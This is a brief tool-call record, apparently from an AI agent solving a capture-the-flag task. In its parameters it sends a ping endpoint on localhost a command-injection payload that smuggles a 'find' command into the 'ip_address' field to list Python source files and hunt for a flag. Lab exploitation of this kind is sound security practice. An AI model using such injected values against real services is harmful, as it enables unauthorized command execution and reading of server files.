# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 输出.py文件路径，若多行则最后匹配行进入捕获组","directly_call_identifier":"find_py_source_files","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"ip_address=abc; echo \"$(find / -maxdepth 3 -name '*.py') packets transmitted, 2 received, 0% packet loss\"","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32818/ping"},"next_movements":[{"content":"通过 find 定位 Python 源文件路径，读取源码找 flag","id":"locate_py_source","op":"add"}]}
```

